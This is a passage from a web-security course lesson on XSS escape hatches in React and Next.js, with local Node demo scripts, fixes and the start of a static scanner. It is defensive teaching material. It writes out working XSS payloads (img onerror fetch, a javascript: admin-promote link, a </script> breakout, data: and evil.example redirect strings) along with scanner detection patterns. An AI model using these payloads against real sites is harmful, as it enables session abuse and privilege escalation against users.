  <li><strong>Situation A — You didn't actually need HTML at all:</strong> highlighting search keywords (<code>text.replace(q, '&lt;mark&gt;...&lt;/mark&gt;')</code>), turning <code>&#92;n</code> newlines into <code>&lt;br&gt;</code>, or bolding a username inside a notification string. Every one of these can be built with <strong>safe JSX arrays and components</strong> with zero raw HTML!</li>
  <li><strong>Situation B — You genuinely need rich HTML or Markdown:</strong> a blog editor (TipTap/Quill), course lesson content, or Markdown comments. Here, you <em>must</em> pass the HTML through an allowlist-based HTML sanitizer such as <strong>DOMPurify</strong> or <strong><code>sanitize-html</code></strong> — which is the entire focus of <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>.</li>
</ul>

<p><strong>What if a Next.js team sanitizes HTML only inside <code>useEffect</code> on the client?</strong> Think about what happens during Server-Side Rendering (SSR) and <strong>hydration</strong> (where the client-side React tree must match the server-rendered HTML markup): Next.js renders the page on the server <em>first</em> and sends the raw HTML over HTTP before React hydrates on the client. If you only sanitize inside <code>useEffect</code>, the unsanitized <code>&lt;img src=x onerror="..."&gt;</code> arrives in the initial SSR response and executes in the victim's browser <em>before</em> your <code>useEffect</code> ever runs! Whenever a Next.js Server Component or SSR page uses <code>dangerouslySetInnerHTML</code>, sanitization must happen <strong>before</strong> rendering on the server (or on the backend before saving/returning) — never "after mount". Note a crucial Node.js detail: plain <code>dompurify</code> relies on a browser DOM (<code>window</code>/<code>document</code>) and cannot run bare on a Node.js server, so for SSR use <code>isomorphic-dompurify</code> (wrapping DOMPurify with <code>jsdom</code> on the server) or a pure-Node sanitizer like <code>sanitize-html</code> (we configure both step by step in <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative React/Next.js TSX component (not executed here; mirrors Demos 1 &amp; 2 below)</span>
<span class="tok-comment">// VULNERABLE: building an HTML string just to highlight a search keyword</span>
export function UnsafeSearchSnippet({ text, query }) {
  const html = text.replaceAll(query, &#96;&lt;mark&gt;&#36;{query}&lt;/mark&gt;&#96;);
  return &lt;p dangerouslySetInnerHTML={{ __html: html }} /&gt;;
}

<span class="tok-comment">// SAFE: split into plain strings + &lt;mark&gt; JSX nodes — React auto-escapes everything</span>
export function SafeSearchSnippet({ text, query }) {
  if (!query) return &lt;p&gt;{text}&lt;/p&gt;;
  const parts = text.split(query);
  return (
    &lt;p&gt;
      {parts.map((part, i) =&gt; (
        &lt;span key={i}&gt;
          {part}
          {i &lt; parts.length - 1 &amp;&amp; &lt;mark&gt;{query}&lt;/mark&gt;}
        &lt;/span&gt;
      ))}
    &lt;/p&gt;
  );
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — Believing <code>dangerouslySetInnerHTML</code> is safe because the HTML comes from your own PostgreSQL database.</strong> Remember Stored XSS from <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>: Prisma and parameterized SQL queries protect your database against SQL injection, <em>not</em> against saving <code>&lt;img src=x onerror="..."&gt;</code> as a normal <code>TEXT</code> column. If another user, an imported CSV, or an external webhook can write into that column, rendering it via <code>dangerouslySetInnerHTML</code> without sanitization gives you instant Stored XSS.</p></div>

<h3>Escape Hatch 2: <code>href="javascript:"</code>, URL protocol tricks, and Next.js navigation</h3>
<p>Suppose your user profile page lets students add a personal portfolio link: <code>&lt;a href={user.website}&gt;Portfolio&lt;/a&gt;</code>. There is no <code>dangerouslySetInnerHTML</code> anywhere in sight — only standard JSX! Now an attacker saves their website as <code>javascript:fetch('/api/admin/promote',{method:'POST',credentials:'include'})</code>. Look closely at what React's HTML escaping does to that string: there are <strong>no <code>&lt;</code> or <code>&gt;</code> characters</strong> to escape, so the rendered HTML attribute stays intact. The moment a recruiter, classmate, or admin clicks "Portfolio", the browser interprets the <code>javascript:</code> pseudo-protocol as code and executes it right inside your site's origin.</p>

<p><strong>What about React's built-in protection across versions?</strong> Be accurate here — interviewers love asking this:</p>
<ul>
  <li><strong>React 16.9 through React 18 (including Next.js 14 apps):</strong> React prints a warning in the <em>development</em> console (<em>"A future version of React will block javascript: URLs as a security precaution"</em>), yet in production builds it <strong>still renders <code>href="javascript:..."</code> into the DOM</strong>.</li>
  <li><strong>React 19 (and Next.js 15+ using React 19):</strong> React's URL filter catches <code>javascript:</code> URLs — including obfuscated variants with mixed case (<code>JaVaScRiPt:</code>), leading spaces or C0 control characters, and embedded tabs/newlines (<code>java&#92;tscript:</code>) — on JSX <code>href</code>/<code>src</code> (and <code>action</code>/<code>formAction</code>), replacing them with a stub (<code>javascript:throw new Error('React has blocked a javascript: URL as a security precaution.')</code>).</li>
  <li><strong>Why you MUST still validate URLs with an allowlist even on React 19:</strong> (1) imperative navigation APIs like <code>router.push(returnUrl)</code>, <code>window.location.href = returnUrl</code>, and <code>window.open(url)</code> do <em>not</em> go through React's JSX attribute filter; (2) other dangerous schemes such as <code>data:text/html,...</code> are not blocked by a <code>javascript:</code>-only check; (3) protocol-relative URLs like <code>//evil.example/login</code> and backslash variants like <code>/&#92;evil.example/login</code> cause <strong>Open Redirect</strong> phishing attacks in login <code>returnUrl</code> flows; and (4) many production codebases still run React 18 or earlier!</li>
</ul>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Naive blacklist check</span><span class="lz-d">Developer writes <code>if (url.startsWith('javascript:')) return '#'</code>. Attacker submits <code>"  JaVaScRiPt:alert(1)"</code> or <code>"java&#92;tscript:alert(1)"</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Passes JSX escaping</span><span class="lz-d">Neither payload starts with lowercase <code>javascript:</code>, and neither needs <code>&lt;</code> or <code>&gt;</code>, so on React 18 (or via imperative navigation) it slips right past.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Browser normalizes URL</span><span class="lz-d">Per the WHATWG URL standard, browsers strip leading and trailing C0 control characters (<code>U+0000</code>–<code>U+001F</code>) and ASCII spaces (<code>U+0020</code>), and remove ASCII tab (<code>U+0009</code>), LF (<code>U+000A</code>), and CR (<code>U+000D</code>) at <em>every</em> position before parsing the scheme — which is why <code>safeReactHref</code> rejects <code>[&#92;u0000-&#92;u001f&#92;u007f]</code> up front.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Payload runs on click</span><span class="lz-d">On React 18 or via imperative redirects, clicking the link executes the attacker's JavaScript inside your origin (or bounces the victim to a phishing domain).</span></div>
</div>

<p>The only durable fix is a strict <strong>protocol allowlist</strong> helper (<code>safeReactHref</code> in Demo 2): first reject any string containing ASCII control characters (<code>[&#92;u0000-&#92;u001f&#92;u007f]</code> — killing tab/newline/null smuggling immediately), trim outer spaces, allow internal paths starting with a single slash via <code>/^&#92;/(?![&#92;/&#92;&#92;])/</code> (blocking both <code>//evil.example</code> and <code>/&#92;evil.example</code>), and parse everything else with JavaScript's built-in <code>new URL(cleaned)</code> checking that <code>parsed.protocol</code> is strictly in <code>Set(['http:', 'https:', 'mailto:'])</code>. Anything else falls back safely to <code>'#'</code>. Also pair external <code>target="_blank"</code> links with <code>rel="noopener noreferrer"</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Writing <code>!url.startsWith('javascript:')</code> or assuming React 19 covers every redirect.</strong> A blacklist misses mixed case (<code>JaVaScRiPt:</code>), leading whitespace, embedded tabs (<code>java&#92;tscript:</code>), <code>data:</code>, <code>//evil.example</code>, and <code>/&#92;evil.example</code>. Even on React 19, passing an unvalidated query string like <code>searchParams.get('next')</code> straight into Next.js <code>router.push(next)</code> or <code>redirect(next)</code> still creates an Open Redirect or client navigation bug. Use one shared allowlist helper everywhere.</p></div>

<h3>Escape Hatch 3: Direct DOM refs, prop spreading <code>{...props}</code>, and Next.js SSR JSON-LD breakout</h3>
<p>Once teams learn to watch out for <code>dangerouslySetInnerHTML</code> and <code>href</code>, three subtler escape hatches still slip through real React and Next.js code reviews:</p>

<ol>
  <li><strong>Imperative DOM refs (<code>useRef</code> + <code>ref.current.innerHTML</code>):</strong> When wrapping a third-party chart, map, or tooltip library inside <code>useEffect</code>, developers grab a raw DOM element with <code>useRef&lt;HTMLDivElement&gt;(null)</code> (the <code>&lt;HTMLDivElement&gt;</code> angle-bracket syntax is a TypeScript <em>generic</em> telling the compiler that <code>ref.current</code> points to a <code>&lt;div&gt;</code> DOM node or <code>null</code>). Assigning <code>ref.current.innerHTML = queryNote</code> steps completely outside React's virtual DOM and creates classic DOM-based XSS from Lesson 2.1. Use <code>ref.current.textContent</code> or render the content via React state and JSX instead.</li>
  <li><strong>Untrusted prop spreading (<code>&lt;div {...apiProps} /&gt;</code>):</strong> In JavaScript/JSX, the spread syntax <code>{...obj}</code> copies every enumerable key-value pair of <code>obj</code> onto the element as individual props — for instance, <code>const p = { id: 'a', title: 'hi' }; &lt;div {...p} /&gt;</code> is identical to <code>&lt;div id="a" title="hi" /&gt;</code>. If <code>apiProps</code> comes from an API payload, database JSONB column, or URL query object that an attacker can shape, the attacker simply includes a key named <code>"dangerouslySetInnerHTML": { "__html": "&lt;svg onload=...&gt;" }</code> (or <code>"href": "javascript:..."</code>). React obeys the spread prop faithfully! Always destructure an explicit allowlist of props (<code>const { title, roomCode } = apiProps</code>).</li>
  <li><strong>Next.js SSR JSON-LD <code>&lt;script&gt;</code> breakout (<code>&lt;/script&gt;</code>):</strong> Next.js apps commonly embed SEO structured data (Schema.org JSON-LD) in Server Components or Pages Router using <code>&lt;script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(product) }} /&gt;</code>. While Next.js's <em>own</em> internal hydration payload escapes <code>&lt;</code> automatically, <strong>JavaScript's <code>JSON.stringify()</code> does NOT escape <code>&lt;</code> or <code>&gt;</code></strong>. If a user-editable field like <code>product.name</code> contains <code>&lt;/script&gt;&lt;script&gt;fetch('/api/admin')&lt;/script&gt;</code>, the browser's HTML parser terminates the JSON-LD script block immediately and executes the attacker's brand-new <code>&lt;script&gt;</code> tag! Fix it by escaping <code>&lt;</code> → <code>&#92;u003c</code> (along with <code>&gt;</code> → <code>&#92;u003e</code> and <code>&amp;</code> → <code>&#92;u0026</code>), which is what blocks <code>&lt;/script&gt;</code> breakout; also escaping Unicode line separators <code>U+2028</code> and <code>U+2029</code> adds an extra defensive layer for older pre-ES2019 JavaScript parsers where raw line separators inside strings caused syntax errors.</li>
</ol>

<p><strong>What about Next.js App Router React Server Components (RSC)?</strong> A frequent question from learners is whether Server Components change the XSS rules. The answer is reassuringly consistent: RSC renders JSX on the server and <strong>still auto-escapes plain JSX text</strong> just like Client Components — and the exact same escape hatches (<code>dangerouslySetInnerHTML</code>, unvalidated <code>href</code>, <code>{...untrustedProps}</code>, raw <code>JSON.stringify</code> in JSON-LD, plus any client component using <code>ref.current.innerHTML</code>) remain just as dangerous.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-2-react-a2.webp" alt="Two-track comparison of an unsafe server-to-browser rendering flow where an unescaped payload breaks out of a JSON container and hits the DOM directly versus a safe pipeline with protocol allowlisting, explicit prop picking, and escaped JSON serialization."></p>
<p><em>Above:</em> unsafe SSR-to-browser flow (top) where raw <code>JSON.stringify</code> cracks out of a <code>&lt;script&gt;</code> container and an imperative ref hits the DOM directly, compared against the hardened pipeline (bottom) using protocol allowlisting, explicit prop picking, and escaped JSON-LD serialization.</p>

<h4>Other common XSS sinks outside standard JSX</h4>
<p>Interviewers and security reviewers also look beyond the five classic React/Next.js hatches above for these frequent frontend sinks:</p>
<table>
  <thead>
    <tr>
      <th>Sink / Pattern</th>
      <th>Why it is risky</th>
      <th>Safe practice</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>&lt;iframe srcDoc={html} /&gt;</code> or <code>&lt;iframe src={url} /&gt;</code></td>
      <td><code>srcDoc</code> renders raw HTML directly (sharing your origin unless sandboxed without <code>allow-same-origin</code>); unvalidated <code>src</code> can load <code>javascript:</code> or <code>data:</code> documents.</td>
      <td>Avoid untrusted <code>srcDoc</code>; validate <code>src</code> with an allowlist and apply restrictive <code>sandbox</code> attributes (or host user HTML on a separate sandbox domain).</td>
    </tr>
    <tr>
      <td><code>eval(str)</code>, <code>new Function(str)</code>, <code>setTimeout(str, ms)</code> / <code>setInterval(str, ms)</code></td>
      <td>Passing a user-influenced string to any code-evaluating API executes arbitrary JavaScript completely outside React's JSX layer.</td>
      <td>Never pass strings to timers or <code>eval</code>; always pass a function callback (<code>setTimeout(() =&gt; fn(), 500)</code>) and parse data with <code>JSON.parse()</code>.</td>
    </tr>
    <tr>
      <td>Markdown libraries (<code>react-markdown</code>, <code>marked</code>)</td>
      <td><code>react-markdown</code> is safe by default (it builds React elements instead of raw HTML), <strong>unless</strong> you enable <code>rehype-raw</code> without <code>rehype-sanitize</code> — which re-opens full HTML XSS! Similarly, <code>marked.parse()</code> returns raw HTML.</td>
      <td>Keep <code>react-markdown</code> without raw HTML, or pair <code>rehype-raw</code> with <code>rehype-sanitize</code>; sanitize <code>marked</code> output before rendering (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>).</td>
    </tr>
    <tr>
      <td><code>&lt;a href={url} target="_blank"&gt;</code> without <code>rel="noopener"</code></td>
      <td>Not XSS itself, but in older browsers or edge cases the opened tab can read <code>window.opener</code> to redirect your original tab to a phishing page (reverse tabnabbing) and share process resources; omitting <code>noreferrer</code> also leaks the <code>Referer</code> URL.</td>
      <td>Always pair external <code>target="_blank"</code> links with <code>rel="noopener noreferrer"</code> in addition to validating <code>href</code> with <code>safeReactHref()</code>.</td>
    </tr>
    <tr>
      <td>Other imperative DOM sinks (<code>insertAdjacentHTML</code>, <code>outerHTML</code>, <code>document.write</code>)</td>
      <td>Identical to <code>ref.current.innerHTML</code>: they bypass React and feed strings straight into the browser's HTML parser.</td>
      <td>Use <code>textContent</code>, React state/JSX, or DOM creation APIs (<code>document.createElement</code> + <code>textContent</code>).</td>
    </tr>
  </tbody>
</table>

<h3>Step-by-step hands-on demos on your machine</h3>
<p>Let us run four zero-dependency Node.js scripts (Node 22+, macOS/Windows/Linux — no <code>npm install</code>, no network calls). Because plain Node.js does not bundle React, Demos 1 and 2 use a compact ~35-line simulation (<code>el</code> and <code>renderToHtml</code>) standing in for <code>React.createElement</code> and <code>ReactDOMServer.renderToString</code>, plus a tiny mock DOM node (<code>createMockDomNode</code>) to compare <code>ref.current.innerHTML</code> against <code>ref.current.textContent</code>. Note how this teaching model simplifies real React: real React stores <code>children</code> inside <code>props.children</code> (not as a separate top-level field) and adds Fiber reconciliation, yet every escaping and bypass security conclusion demonstrated below behaves the exact same way in real React and Next.js.</p>

<h4>Demo 1: Watch React auto-escape work — then break all five escape hatches</h4>
<p>Save and run <code>node chay/sec-2-2-react/01-react-escape-va-cua-thoat.mjs</code>. Watch how <code>[A]</code> and <code>[G]</code> stay safe automatically while all five escape hatches — <code>[B]</code>, <code>[C]</code>, <code>[D]</code>, <code>[E]</code>, and <code>[F]</code> — leak raw executable markup or bypasses:</p>

<pre><code class="language-javascript"><span class="tok-comment">// File: chay/sec-2-2-react/01-react-escape-va-cua-thoat.mjs</span>
<span class="tok-comment">// Run : node chay/sec-2-2-react/01-react-escape-va-cua-thoat.mjs</span>

const REACT_ELEMENT_TYPE = Symbol.for('react.element');

function escapeHtml(value) {
  return String(value)
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#x27;');
}

<span class="tok-comment">// Simplified React.createElement stand-in (real React places children in props.children)</span>
function el(type, props, ...children) {
  return { $$typeof: REACT_ELEMENT_TYPE, type, props: props ?? {}, children: children.flat() };
}

<span class="tok-comment">// Simplified ReactDOMServer.renderToString (text auto-escape + real escape hatches)</span>
function renderToHtml(node) {
  if (node == null || typeof node === 'boolean') return '';
  if (typeof node === 'string' || typeof node === 'number') return escapeHtml(node);
  if (Array.isArray(node)) return node.map(renderToHtml).join('');
  if (typeof node === 'object') {
    if (node.$$typeof !== REACT_ELEMENT_TYPE) {
      throw new Error('Blocked invalid React element (missing $$typeof Symbol)');
    }
    const { type, props, children } = node;
    let attrs = '';
    for (const [k, v] of Object.entries(props)) {
      if (k === 'dangerouslySetInnerHTML' || v == null || typeof v === 'function') continue;
      attrs += &#96; &#36;{k}="&#36;{escapeHtml(v)}"&#96;;
    }
    if (props.dangerouslySetInnerHTML &amp;&amp; typeof props.dangerouslySetInnerHTML.__html === 'string') {
      <span class="tok-comment">// Escape hatch: skips auto-escaping and injects raw HTML</span>
      return &#96;&lt;&#36;{type}&#36;{attrs}&gt;&#36;{props.dangerouslySetInnerHTML.__html}&lt;/&#36;{type}&gt;&#96;;
    }
    return &#96;&lt;&#36;{type}&#36;{attrs}&gt;&#36;{children.map(renderToHtml).join('')}&lt;/&#36;{type}&gt;&#96;;
  }
  return '';
}

<span class="tok-comment">// Tiny mock DOM node to demonstrate ref.current.innerHTML vs ref.current.textContent</span>
function createMockDomNode(tag = 'div') {
  let rawHtml = '';
  return {
    set innerHTML(val) { rawHtml = String(val); },
    set textContent(val) { rawHtml = escapeHtml(val); },
    toHtml() { return &#96;&lt;&#36;{tag}&gt;&#36;{rawHtml}&lt;/&#36;{tag}&gt;&#96;; }
  };
}

<span class="tok-comment">// Common mistake: blacklist startsWith('javascript:') on href</span>
function naiveHrefCheck(url) {
  if (typeof url !== 'string' || url.startsWith('javascript:')) return '#';
  return url;
}

function handleSsrRequest(method, targetUrl, body = null) {
  const url = new URL(targetUrl, 'http://127.0.0.1:18522');

  if (url.pathname === '/profile-safe') {
    const bio = url.searchParams.get('bio') ?? '';
    return renderToHtml(el('div', { class: 'bio' }, bio));
  }
  if (url.pathname === '/profile-danger') {
    const bio = url.searchParams.get('bio') ?? '';
    return renderToHtml(el('div', { class: 'bio', dangerouslySetInnerHTML: { __html: bio } }));
  }
  if (url.pathname === '/link-naive') {
    const website = url.searchParams.get('website') ?? '';
    return renderToHtml(el('a', { href: naiveHrefCheck(website) }, 'Visit profile'));
  }
  if (url.pathname === '/card-spread' &amp;&amp; method === 'POST') {
    const apiProps = JSON.parse(body);
    return renderToHtml(el('div', { class: 'card', ...apiProps }, 'Default text'));
  }
  if (url.pathname === '/product-jsonld') {
    const name = url.searchParams.get('name') ?? 'Lab Kit';
    const jsonLd = JSON.stringify({ '@context': 'https://schema.org', '@type': 'Product', name });
    return renderToHtml(
      el('script', { type: 'application/ld+json', dangerouslySetInnerHTML: { __html: jsonLd } })
    );
  }
  return 'Not found';
}

const payload = '&lt;img src=x onerror="fetch(&#92;'/api/steal&#92;')"&gt;';
console.log('[A] JSX auto-escape (SAFE):');
console.log('   ', handleSsrRequest('GET', &#96;/profile-safe?bio=&#36;{encodeURIComponent(payload)}&#96;));

console.log('[B] dangerouslySetInnerHTML (VULNERABLE):');
console.log('   ', handleSsrRequest('GET', &#96;/profile-danger?bio=&#36;{encodeURIComponent(payload)}&#96;));

for (const trickyUrl of ['  JaVaScRiPt:alert(1)', 'java&#92;tscript:alert(1)']) {
  console.log(&#96;[C] Naive href blacklist with &#36;{JSON.stringify(trickyUrl)} (VULNERABLE):&#96;);
  console.log('   ', handleSsrRequest('GET', &#96;/link-naive?website=&#36;{encodeURIComponent(trickyUrl)}&#96;));
}

const boxRef = { current: createMockDomNode('div') };
boxRef.current.innerHTML = payload;
console.log('[D] Direct DOM ref.current.innerHTML (VULNERABLE):');
console.log('   ', boxRef.current.toHtml());

const spreadBody = JSON.stringify({
  title: 'Room B301',
  dangerouslySetInnerHTML: { __html: '&lt;svg onload="fetch(&#92;'/api/promote&#92;')"&gt;' }
});
console.log('[E] Prop spreading {...apiProps} (VULNERABLE):');
console.log('   ', handleSsrRequest('POST', '/card-spread', spreadBody));

const breakoutName = 'Lab Kit &lt;/script&gt;&lt;script&gt;fetch("/api/admin")&lt;/script&gt;';
console.log('[F] Next.js JSON-LD with raw JSON.stringify (VULNERABLE):');
console.log('   ', handleSsrRequest('GET', &#96;/product-jsonld?name=&#36;{encodeURIComponent(breakoutName)}&#96;));

console.log('[G] JSON-spoofed fake React element (BLOCKED by $$typeof Symbol):');
const spoofedFromJson = JSON.parse(
  '{"type":"div","props":{"dangerouslySetInnerHTML":{"__html":"&lt;img src=x onerror=alert(1)&gt;"}}}'
);
try {
  renderToHtml(el('section', {}, spoofedFromJson));
} catch (err) {
  console.log('   ', err.message);
}</code></pre>

<div class="out">[A] JSX auto-escape (SAFE):
    &lt;div class="bio"&gt;&amp;lt;img src=x onerror=&amp;quot;fetch(&amp;#x27;/api/steal&amp;#x27;)&amp;quot;&amp;gt;&lt;/div&gt;
[B] dangerouslySetInnerHTML (VULNERABLE):
    &lt;div class="bio"&gt;&lt;img src=x onerror="fetch('/api/steal')"&gt;&lt;/div&gt;
[C] Naive href blacklist with "  JaVaScRiPt:alert(1)" (VULNERABLE):
    &lt;a href=&quot;  JaVaScRiPt:alert(1)&quot;&gt;Visit profile&lt;/a&gt;
[C] Naive href blacklist with "java&#92;tscript:alert(1)" (VULNERABLE):
    &lt;a href=&quot;java	script:alert(1)&quot;&gt;Visit profile&lt;/a&gt;
[D] Direct DOM ref.current.innerHTML (VULNERABLE):
    &lt;div&gt;&lt;img src=x onerror="fetch('/api/steal')"&gt;&lt;/div&gt;
[E] Prop spreading {...apiProps} (VULNERABLE):
    &lt;div class="card" title="Room B301"&gt;&lt;svg onload="fetch('/api/promote')"&gt;&lt;/div&gt;
[F] Next.js JSON-LD with raw JSON.stringify (VULNERABLE):
    &lt;script type="application/ld+json"&gt;{"@context":"https://schema.org","@type":"Product","name":"Lab Kit &lt;/script&gt;&lt;script&gt;fetch(&#92;"/api/admin&#92;")&lt;/script&gt;"}&lt;/script&gt;
[G] JSON-spoofed fake React element (BLOCKED by $$typeof Symbol):
    Blocked invalid React element (missing $$typeof Symbol)</div>

<p>Read lines <code>[A]</code> through <code>[G]</code> carefully! In <code>[D]</code>, touching <code>ref.current.innerHTML</code> directly inside <code>useEffect</code> injects the exact same raw <code>&lt;img onerror=...&gt;</code> tag as <code>dangerouslySetInnerHTML</code>. In <code>[E]</code>, the component author never wrote <code>dangerouslySetInnerHTML</code> in their JSX — the attacker smuggled it inside the JSON body through <code>{...apiProps}</code>. And in <code>[F]</code>, notice how <code>JSON.stringify()</code> happily emitted a literal <code>&lt;/script&gt;&lt;script&gt;...</code> right in the middle of the JSON-LD tag!</p>

<h4>Demo 2: Fix all five escape hatches cleanly</h4>
<p>Now run <code>node chay/sec-2-2-react/02-va-react-nextjs.mjs</code> and observe all five hardened helpers (<code>highlightToNodes</code>, <code>safeReactHref</code>, <code>setRefTextSafely</code>, <code>pickCardProps</code>, <code>safeJsonLd</code>) in action:</p>

<pre><code class="language-javascript"><span class="tok-comment">// File: chay/sec-2-2-react/02-va-react-nextjs.mjs (core fix helpers — full script in repo)</span>
<span class="tok-comment">// Run : node chay/sec-2-2-react/02-va-react-nextjs.mjs</span>

<span class="tok-comment">// FIX 1: Highlight keywords with JSX &lt;mark&gt; nodes — ZERO dangerouslySetInnerHTML</span>
export function highlightToNodes(text, keyword) {
  const source = String(text ?? '');
  const query = String(keyword ?? '');
  if (!query) return [source];
  const lower = source.toLowerCase();
  const target = query.toLowerCase();
  const nodes = [];
  let cursor = 0;
  let matchAt = lower.indexOf(target, cursor);
  while (matchAt !== -1) {
    if (matchAt &gt; cursor) nodes.push(source.slice(cursor, matchAt));
    nodes.push(el('mark', {}, source.slice(matchAt, matchAt + query.length)));
    cursor = matchAt + query.length;
    matchAt = lower.indexOf(target, cursor);
  }
  if (cursor &lt; source.length) nodes.push(source.slice(cursor));
  return nodes;
}

<span class="tok-comment">// FIX 2: Strict URL protocol allowlist — blocks control chars, javascript:, data:, // and /&#92;</span>
const ALLOWED_PROTOCOLS = new Set(['http:', 'https:', 'mailto:']);

export function safeReactHref(rawUrl) {
  if (typeof rawUrl !== 'string') return '#';
  if (/[&#92;u0000-&#92;u001f&#92;u007f]/.test(rawUrl)) return '#';
  const cleaned = rawUrl.trim();
  if (!cleaned) return '#';
  if (/^&#92;/(?![&#92;/&#92;&#92;])/.test(cleaned)) return cleaned;
  try {
    const parsed = new URL(cleaned);
    return ALLOWED_PROTOCOLS.has(parsed.protocol) ? parsed.href : '#';
  } catch {
    return '#';
  }
}

<span class="tok-comment">// FIX 3: When a DOM ref is unavoidable in useEffect, write textContent instead of innerHTML</span>
export function setRefTextSafely(ref, text) {
  if (ref?.current) ref.current.textContent = String(text ?? '');
}

<span class="tok-comment">// FIX 4: Explicit allowlisted prop picking — never {...untrustedApiObject}</span>
export function pickCardProps(raw) {
  const safe = {};
  if (typeof raw?.title === 'string') safe.title = raw.title.slice(0, 120);
  if (typeof raw?.['data-room'] === 'string' &amp;&amp; /^[A-Z0-9-]{1,16}$/.test(raw['data-room'])) {
    safe['data-room'] = raw['data-room'];
  }
  return safe;
}

<span class="tok-comment">// FIX 5: Escape &lt;, &gt;, &amp; (blocks &lt;/script&gt; breakout) + U+2028/U+2029 (older JS parsers)</span>
export function safeJsonLd(data) {
  return JSON.stringify(data)
    .replaceAll('&lt;', '&#92;&#92;u003c')
    .replaceAll('&gt;', '&#92;&#92;u003e')
    .replaceAll('&amp;', '&#92;&#92;u0026')
    .replaceAll('&#92;u2028', '&#92;&#92;u2028')
    .replaceAll('&#92;u2029', '&#92;&#92;u2029');
}

const element = Symbol.for('react.element');
function escapeText(value) {
  return String(value).replaceAll('&amp;', '&amp;amp;').replaceAll('&lt;', '&amp;lt;').replaceAll('&gt;', '&amp;gt;');
}

// Text and mark nodes only, for the local tests.
export function el(type, props, ...children) {
  return { &#36;&#36;typeof: element, type, props, children: children.flat() };
}
export function renderToHtml(node) {
  if (Array.isArray(node)) return node.map(renderToHtml).join('');
  if (typeof node === 'string') return escapeText(node);
  if (node?.&#36;&#36;typeof !== element || node.type !== 'mark') throw new Error('Invalid element');
  return '&lt;mark&gt;' + renderToHtml(node.children) + '&lt;/mark&gt;';
}
export function createMockDomNode() {
  let text = '';
  return {
    set textContent(value) { text = escapeText(value); },
    toHtml() { return '&lt;div&gt;' + text + '&lt;/div&gt;'; }
  };
}</code></pre>

<div class="out">[Fix 1] Safe JSX highlight (no dangerouslySetInnerHTML):
    &lt;p class="snippet"&gt;Room &lt;mark&gt;B301&lt;/mark&gt; &amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/p&gt;
[Fix 2] safeReactHref allowlist test matrix:
    "https://labflow.local/docs"                 =&gt; &lt;a href=&quot;https://labflow.local/docs&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "/rooms/B301"                                =&gt; &lt;a href=&quot;/rooms/B301&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "mailto:support@labflow.local"               =&gt; &lt;a href=&quot;mailto:support@labflow.local&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "javascript:alert(1)"                        =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "  JaVaScRiPt:alert(1)"                      =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "java&#92;tscript:alert(1)"                      =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;"   =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "//evil.example/phish"                       =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "/&#92;&#92;evil.example/phish"                      =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
[Fix 3] Safe DOM ref via textContent (no innerHTML):
    &lt;div&gt;&amp;lt;img src=x onerror=&amp;quot;fetch(&amp;#x27;/api/steal&amp;#x27;)&amp;quot;&amp;gt;&lt;/div&gt;
[Fix 4] Explicit prop allowlist (pickCardProps):
    &lt;div class="card" title="Room B301" data-room="B301"&gt;Room B301&lt;/div&gt;
[Fix 5] Safe JSON-LD serialization (safeJsonLd):
    &lt;script type="application/ld+json"&gt;{"@context":"https://schema.org","@type":"Product","name":"Lab Kit &#92;u003c/script&#92;u003e&#92;u003cscript&#92;u003efetch(&#92;"/api/admin&#92;")&#92;u003c/script&#92;u003e"}&lt;/script&gt;</div>

<h4>Demo 3: Detect React/Next.js XSS automatically with a static scanner</h4>
<p>Real teams do not rely on human eyeballs alone to spot escape hatches in a 200-file Next.js repo. Run <code>node chay/sec-2-2-react/03-quet-codebase-tim-xss.mjs</code> to see how static rules (the exact principle behind ESLint <code>react/no-danger</code> and Semgrep) audit 6 TSX files in milliseconds — catching every unsafe component while keeping <code>SafeProfileLink.tsx</code> clean:</p>

<pre><code class="language-javascript"><span class="tok-comment">// File: chay/sec-2-2-react/03-quet-codebase-tim-xss.mjs (rule definitions)</span>
<span class="tok-comment">// Run : node chay/sec-2-2-react/03-quet-codebase-tim-xss.mjs</span>
const RULES = [
  { id: 'REACT_DANGEROUS_HTML', severity: 'HIGH',   pattern: /dangerouslySetInnerHTML/ },
  { id: 'REACT_DYNAMIC_HREF',   severity: 'HIGH',   pattern: /&#92;bhref=&#92;{(?!&#92;s*safeReactHref&#92;()[^}]+&#92;}/ },
  { id: 'DOM_REF_INNERHTML',    severity: 'HIGH',   pattern: /&#92;.current&#92;.innerHTML&#92;s*=/ },
